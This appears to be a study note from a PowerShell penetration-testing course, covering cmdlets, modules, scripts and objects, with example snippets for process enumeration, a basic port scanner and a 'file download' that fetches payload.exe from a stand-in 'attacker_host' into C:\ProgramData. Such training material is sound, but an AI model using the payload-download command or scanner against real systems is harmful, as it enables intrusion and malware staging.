# 02 - PowerShell Fundamentals

> **Chapter 2**: Core PowerShell Concepts for Penetration Testing

## 🎯 Overview

This chapter covers the fundamental building blocks of PowerShell that are essential for penetration testing: CLI usage, cmdlets, modules, scripts, and objects.

## 🖥️ [[PowerShell CLI Usage]] - Command Line Interface

### Basic Structure
- **Location**: `C:\Windows\System32\WindowsPowerShell\v1.0\`
- **Executable**: `powershell.exe`
- **Interface**: Familiar blue console window
- **Architecture**: Both 32-bit and 64-bit versions available

### Key Features
- **Built-in Help System**: Comprehensive documentation
- **Tab Completion**: Automatic command completion
- **Command History**: Access to previous commands
- **ISE Integration**: Integrated Scripting Environment

### **[[PowerShell CLI Usage]]**
Essential command-line parameters and techniques for pentest operations.

## ⚡ [[PowerShell Cmdlets]] - Core Commands

### What are Cmdlets?
- **Definition**: Native PowerShell commands derived from .NET Framework classes
- **Format**: Verb-Noun naming convention (e.g., `Get-Process`)
- **Function**: Lightweight scripts performing single functions
- **Output**: Return objects (not just text)

### Essential Cmdlets for Pentesting
- **[[Get-Process]]** - Process enumeration
- **[[Get-ChildItem]]** - File system navigation
- **[[Get-WmiObject]]** - System information gathering
- **[[Get-Service]]** - Service enumeration
- **[[Get-Content]]** - File content reading
- **[[Select-String]]** - Text searching and pattern matching

### **[[PowerShell Pipelining]]**
Chaining commands together using the pipe operator (|) for powerful data processing.

## 📦 [[PowerShell Modules]] - Extending Functionality

### Module Concepts
- **Definition**: Collections of PowerShell functionalities grouped in single files
- **Extension**: Typically `.psm1` files
- **Types**: Script, Binary, Dynamic, and Manifest modules
- **Purpose**: Organize and distribute related cmdlets and functions

### Module Management
- **[[Get-Module]]** - List imported modules
- **[[Import-Module]]** - Load modules into current session
- **Module Paths**: `$Env:PSModulePath` locations

### **[[PowerSploit Module]]**
The premier PowerShell exploitation framework for penetration testing.

## 📜 [[PowerShell Scripts]] - Custom Tools

### Script Basics
- **Extension**: `.ps1` files
- **Execution**: `.\script.ps1` from PowerShell console
- **Parameters**: Support for command-line arguments
- **Complexity**: From simple commands to complex applications

### Script Components
- **Variables**: Data storage (`$variable`)
- **Functions**: Reusable code blocks
- **Parameters**: Input handling
- **Error Handling**: Try/catch blocks

### **[[PowerShell Loop Statements]]**
Essential programming constructs for automation and data processing.

## 🔮 [[PowerShell Objects]] - Object-Oriented Approach

### Object Fundamentals
- **Concept**: Everything in PowerShell is an object
- **Origin**: Derived from .NET Framework classes
- **Structure**: Properties (data) and Methods (actions)
- **Advantage**: Rich data manipulation capabilities

### Working with Objects
- **[[Get-Member]]** - Explore object properties and methods
- **Property Access**: `$object.PropertyName`
- **Method Invocation**: `$object.MethodName()`
- **Object Creation**: **[[New-Object]]** cmdlet

### **[[.NET Objects in PowerShell]]**
Creating and manipulating .NET objects for advanced functionality.

## 🛠️ Core Techniques

### 1. **[[System Enumeration with PowerShell]]**
Gathering information about target systems using built-in cmdlets.

### 2. **[[Network Operations with PowerShell]]**
Port scanning, network discovery, and communication.

### 3. **[[File Operations with PowerShell]]**
Reading, writing, and manipulating files and directories.

### 4. **[[Registry Operations with PowerShell]]**
Accessing and modifying Windows Registry for persistence and information gathering.

## 🔗 Practical Examples

### Basic Process Enumeration
```powershell
# Get all processes
Get-Process

# Get specific processes with detailed info
Get-Process chrome, firefox | Format-List Path, Id

# Get unique process names
Get-Process | Sort-Object -Unique | Select-Object ProcessName
```

### Simple Port Scanner
```powershell
$ports = (81, 444)
$ip = "192.168.13.250"
foreach ($port in $ports) {
    try {
        $socket = New-Object System.Net.Sockets.TcpClient($ip, $port)
        echo "$ip:$port - Open"
        $socket = $null
    } catch {
        echo "$ip:$port - Closed"
    }
}
```

### File Download Example
```powershell
$file = "C:\ProgramData\payload.exe"
$payload_url = "https://attacker_host/payload.exe"
$webclient = New-Object System.Net.WebClient
$webclient.DownloadFile($payload_url, $file)
```

## 📚 Learning Progression

1. **[[PowerShell CLI Usage]]** - Master the command-line interface
2. **[[PowerShell Cmdlets]]** - Learn essential commands
3. **[[PowerShell Pipelining]]** - Chain commands effectively
4. **[[PowerShell Objects]]** - Understand object manipulation
5. **[[PowerShell Modules]]** - Extend functionality
6. **[[PowerShell Scripts]]** - Create custom tools

## 🔗 Related Topics

- **[[PowerShell Execution Policy]]** - Bypassing script restrictions
- **[[PowerShell Remoting]]** - Remote command execution
- **[[PowerShell Obfuscation]]** - Hiding malicious code
- **[[PowerShell Persistence]]** - Maintaining access

## 🏷️ Tags

#powershell #fundamentals #cmdlets #objects #modules #scripts #pentest

---

**Previous**: [[01 - Introduction to PowerShell]]  
**Next**: [[PowerShell CLI Usage]]
